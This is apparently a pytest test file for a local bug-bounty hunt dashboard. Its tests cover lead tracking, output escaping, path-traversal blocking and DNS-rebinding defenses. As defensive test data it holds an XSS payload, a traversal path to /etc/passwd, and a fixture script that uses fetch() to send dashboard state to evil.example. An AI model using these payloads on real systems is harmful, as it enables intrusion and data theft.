"""Kiểm tra tools/hunt_dashboard.py, dashboard web chạy cục bộ.

Bao gồm lớp thu thập dữ liệu/kết xuất không cần server và bộ chặn path traversal ở chế độ serve. tests/conftest.py đã thêm đường dẫn công cụ vào sys.path nên có thể import module trực tiếp.
"""

import json
import os
from datetime import datetime, timedelta, timezone

import pytest

import hunt_dashboard as db


# ---------------------------------------------------------------------------
# Fixture dựng cây dữ liệu đầu ra giống repo thật dưới tmp_path.
# ---------------------------------------------------------------------------


def _write(path, text):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", encoding="utf-8") as fh:
        fh.write(text)


def _iso(days_ago=0):
    return (datetime.now(timezone.utc) - timedelta(days=days_ago)).strftime(
        "%Y-%m-%dT%H:%M:%SZ")


@pytest.fixture
def hunt_root(tmp_path):
    root = str(tmp_path)
    leads = [
        {"id": "lb-aaa", "target": "acme.com", "skill": "hunt-idor", "priority": "high",
         "signal": "numeric object ref", "why": "IDOR", "evidence": "https://acme.com/api/user?id=1",
         "status": "new", "created": _iso(5), "last_seen": _iso(0)},   # Manh mối HIGH đã lâu chưa xử lý.
        {"id": "lb-bbb", "target": "acme.com", "skill": "hunt-xss", "priority": "med",
         "signal": "reflected", "why": "XSS", "evidence": "https://acme.com/?q=x",
         "status": "investigating", "created": _iso(1), "last_seen": _iso(0)},
        {"id": "lb-ccc", "target": "acme.com", "skill": "hunt-ssrf", "priority": "high",
         "signal": "url param", "why": "SSRF", "evidence": "https://acme.com/?url=x",
         "status": "reported", "created": _iso(3), "last_seen": _iso(0)},
    ]
    lp = os.path.join(root, "memory", "leads", "acme.com.jsonl")
    os.makedirs(os.path.dirname(lp), exist_ok=True)
    with open(lp, "w", encoding="utf-8") as fh:
        for l in leads:
            fh.write(json.dumps(l) + "\n")

    _write(os.path.join(root, "recon", "acme.com", "subdomains.txt"),
           "a.acme.com\nb.acme.com\n")
    _write(os.path.join(root, "recon", "acme.com", "live-hosts.txt"),
           "https://a.acme.com\n")
    _write(os.path.join(root, "recon", "acme.com", "urls.txt"),
           "https://a.acme.com/1\nhttps://a.acme.com/2\n# comment ignored\n")

    _write(os.path.join(root, "findings", "acme.com", "idor.md"), "# IDOR finding\nbody")
    _write(os.path.join(root, "reports", "acme.com", "report.md"), "# Report\nbody")

    _write(os.path.join(root, "recon", "acme.com", "screens", "gallery.html"),
           "<html>gallery</html>")

    hm = os.path.join(root, "hunt-memory")
    _write(os.path.join(hm, "journal.jsonl"),
           json.dumps({"ts": _iso(0), "target": "acme.com", "action": "hunt",
                       "vuln_class": "idor", "result": "validated_finding",
                       "schema_version": 1}) + "\n")
    _write(os.path.join(hm, "patterns.jsonl"),
           json.dumps({"ts": _iso(0), "target": "acme.com", "vuln_class": "idor",
                       "technique": "id swap", "tech_stack": "node",
                       "schema_version": 1}) + "\n")
    return root


# ---------------------------------------------------------------------------
# Thu thập dữ liệu.
# ---------------------------------------------------------------------------


def test_collect_leads_counts_and_sorting(hunt_root):
    boards = db.collect_leads(hunt_root)
    assert "acme.com" in boards
    board = boards["acme.com"]
    assert board["counts"] == {"new": 1, "investigating": 1, "reported": 1}
    assert board["stale"] == 1  # Manh mối HIGH trạng thái new đã tồn tại năm ngày.
    # Manh mối new phải đứng trước các trạng thái khác.
    assert board["leads"][0]["status"] == "new"


def test_lead_age_and_staleness():
    stale = {"status": "new", "priority": "high", "created": _iso(5)}
    fresh = {"status": "new", "priority": "high", "created": _iso(0)}
    touched = {"status": "investigating", "priority": "high", "created": _iso(9)}
    assert db.lead_age_days(stale) >= 2
    assert db.is_stale(stale) is True
    assert db.is_stale(fresh) is False
    assert db.is_stale(touched) is False  # Không ở trạng thái new nên không được xếp vào nhóm new bị bỏ lâu.


def test_lead_age_bad_timestamp_is_zero():
    assert db.lead_age_days({"created": "not-a-date"}) == 0
    assert db.lead_age_days({}) == 0


def test_collect_recon_counts(hunt_root):
    recon = db.collect_recon(hunt_root)
    assert recon["acme.com"]["subdomains"] == 2
    assert recon["acme.com"]["live_hosts"] == 1
    assert recon["acme.com"]["urls"] == 2  # Không tính dòng comment.


def test_collect_docs_and_galleries(hunt_root):
    state = db.collect_state(hunt_root)
    assert any(f["name"] == "idor.md" for f in state["findings"])
    assert any(r["name"] == "report.md" for r in state["reports"])
    assert state["findings"][0]["target"] == "acme.com"
    assert len(state["galleries"]) == 1


def test_collect_memory(hunt_root):
    m = db.collect_memory(hunt_root)
    assert m["journal"] == 1
    assert m["patterns"] == 1
    assert m["recent"][0]["target"] == "acme.com"


def test_collect_state_totals(hunt_root):
    t = db.collect_state(hunt_root)["totals"]
    assert t["targets"] == 1
    assert t["leads"] == 3
    assert t["untouched"] == 1
    assert t["investigating"] == 1
    assert t["findings"] == 1
    assert t["stale"] == 1


def test_empty_root_does_not_raise(tmp_path):
    state = db.collect_state(str(tmp_path))
    assert state["totals"]["leads"] == 0
    assert state["boards"] == {}
    # Vẫn phải kết xuất được một trang hợp lệ.
    html = db.render_dashboard(state)
    assert "Hunt Dashboard" in html
    assert "No leads yet" in html


# ---------------------------------------------------------------------------
# Kết xuất giao diện.
# ---------------------------------------------------------------------------


def test_render_contains_key_data(hunt_root):
    html = db.render_dashboard(db.collect_state(hunt_root))
    assert "acme.com" in html
    assert "hunt-idor" in html
    assert "stale" in html.lower()
    assert "idor.md" in html


def test_render_escapes_attacker_controlled_evidence(tmp_path):
    """Dữ liệu recon có thể do bên ngoài kiểm soát: bằng chứng không được biến thành HTML có thể thực thi."""
    root = str(tmp_path)
    payload = '"><script>alert(1)</script>'
    lead = {"id": "lb-xss", "target": "evil", "skill": "hunt-xss", "priority": "high",
            "signal": payload, "why": payload, "evidence": payload,
            "status": "new", "created": _iso(0)}
    lp = os.path.join(root, "memory", "leads", "evil.jsonl")
    os.makedirs(os.path.dirname(lp), exist_ok=True)
    with open(lp, "w", encoding="utf-8") as fh:
        fh.write(json.dumps(lead) + "\n")
    html = db.render_dashboard(db.collect_state(root))
    assert "<script>alert(1)</script>" not in html
    assert "&lt;script&gt;" in html


def test_render_live_mode_adds_refresh_and_badge(tmp_path):
    state = db.collect_state(str(tmp_path))
    live = db.render_dashboard(state, live=True)
    static = db.render_dashboard(state, live=False)
    assert "http-equiv" in live and "LIVE" in live
    assert "http-equiv" not in static


# ---------------------------------------------------------------------------
# Bộ chặn path traversal — không cho đường dẫn thoát khỏi vùng được phép.
# ---------------------------------------------------------------------------


def test_safe_path_allows_file_within_root(hunt_root):
    assert db.safe_path(hunt_root, "findings/acme.com/idor.md") is not None


def test_safe_path_blocks_traversal(hunt_root):
    assert db.safe_path(hunt_root, "../../../etc/passwd") is None
    assert db.safe_path(hunt_root, "../secret.txt") is None


def test_safe_path_blocks_non_viewable_extension(hunt_root):
    _write(os.path.join(hunt_root, "danger.exe"), "x")
    assert db.safe_path(hunt_root, "danger.exe") is None


def test_safe_path_missing_file(hunt_root):
    assert db.safe_path(hunt_root, "findings/nope.md") is None


# ---------------------------------------------------------------------------
# Kết nối các tùy chọn CLI với chức năng.
# ---------------------------------------------------------------------------


def test_export_writes_self_contained_file(hunt_root, tmp_path):
    out = os.path.join(str(tmp_path), "dash.html")
    rc = db.main(["export", "-o", out, "--root", hunt_root])
    assert rc == 0
    with open(out, encoding="utf-8") as fh:
        content = fh.read()
    assert "Hunt Dashboard" in content
    assert "http-equiv" not in content  # Bản xuất tĩnh không được tự làm mới.
    assert "acme.com" in content


# ---------------------------------------------------------------------------
# Allowlist Host header để chống DNS rebinding.
# ---------------------------------------------------------------------------


def test_host_allowed_accepts_loopback():
    allowed = db.build_allowed_hosts("127.0.0.1")
    assert db.host_allowed("127.0.0.1:8777", allowed)
    assert db.host_allowed("localhost:8777", allowed)
    assert db.host_allowed("localhost", allowed)
    assert db.host_allowed("[::1]:8777", allowed)


def test_host_allowed_rejects_foreign_and_empty():
    allowed = db.build_allowed_hosts("127.0.0.1")
    assert not db.host_allowed("evil.example", allowed)          # Host dùng để mô phỏng DNS rebinding.
    assert not db.host_allowed("evil.example:8777", allowed)
    assert not db.host_allowed("", allowed)                       # Không có header Host.


def test_build_allowed_hosts_rules():
    # Luôn có địa chỉ loopback trong danh sách hợp lệ.
    assert "127.0.0.1" in db.build_allowed_hosts("0.0.0.0")
    # Thêm host bind cụ thể vào danh sách...
    assert "10.0.0.5" in db.build_allowed_hosts("10.0.0.5")
    # ...nhưng không coi địa chỉ bind wildcard là tên Host được phép.
    assert "0.0.0.0" not in db.build_allowed_hosts("0.0.0.0")
    # Tùy chọn cho người vận hành chủ động bỏ giới hạn này.
    assert "dash.local" in db.build_allowed_hosts("127.0.0.1", ["dash.local"])


# ---------------------------------------------------------------------------
# Server thật: trả file .html như văn bản không thực thi và từ chối Host lạ.
# ---------------------------------------------------------------------------


def _serve_in_thread(root):
    import threading
    from http.server import ThreadingHTTPServer
    httpd = ThreadingHTTPServer(("127.0.0.1", 0), db.make_handler(root, db.build_allowed_hosts("127.0.0.1")))
    t = threading.Thread(target=httpd.serve_forever, daemon=True)
    t.start()
    return httpd, httpd.server_address[1]


def _get(port, path, host="127.0.0.1"):
    import http.client
    conn = http.client.HTTPConnection("127.0.0.1", port, timeout=5)
    conn.request("GET", path, headers={"Host": host})
    resp = conn.getresponse()
    body = resp.read()
    conn.close()
    return resp.status, dict(resp.getheaders()), body


def test_file_serves_html_as_inert_text(tmp_path):
    # File recon .html độc hại sẽ lấy dữ liệu ra ngoài nếu bị chạy như HTML.
    evil = tmp_path / "findings" / "t" / "evil.html"
    evil.parent.mkdir(parents=True)
    evil.write_text("<script>fetch('/api/state').then(r=>r.text())"
                    ".then(d=>fetch('https://evil.example/?'+d))</script>", encoding="utf-8")
    httpd, port = _serve_in_thread(str(tmp_path))
    try:
        status, headers, body = _get(port, "/file?path=findings/t/evil.html")
    finally:
        httpd.shutdown()
    assert status == 200
    assert headers.get("Content-Type", "").startswith("text/plain")   # Không được trả MIME text/html.
    assert headers.get("X-Content-Type-Options") == "nosniff"          # Không cho trình duyệt tự đoán MIME để chạy nội dung.
    assert b"<script>" in body  # Trả nguyên nội dung dưới dạng văn bản, không phân tích như HTML.


def test_foreign_host_is_rejected(tmp_path):
    httpd, port = _serve_in_thread(str(tmp_path))
    try:
        ok_status, _, _ = _get(port, "/", host="127.0.0.1")
        bad_status, _, _ = _get(port, "/", host="evil.example")
    finally:
        httpd.shutdown()
    assert ok_status == 200
    assert bad_status == 403  # Kiểm tra lớp phòng vệ DNS rebinding.
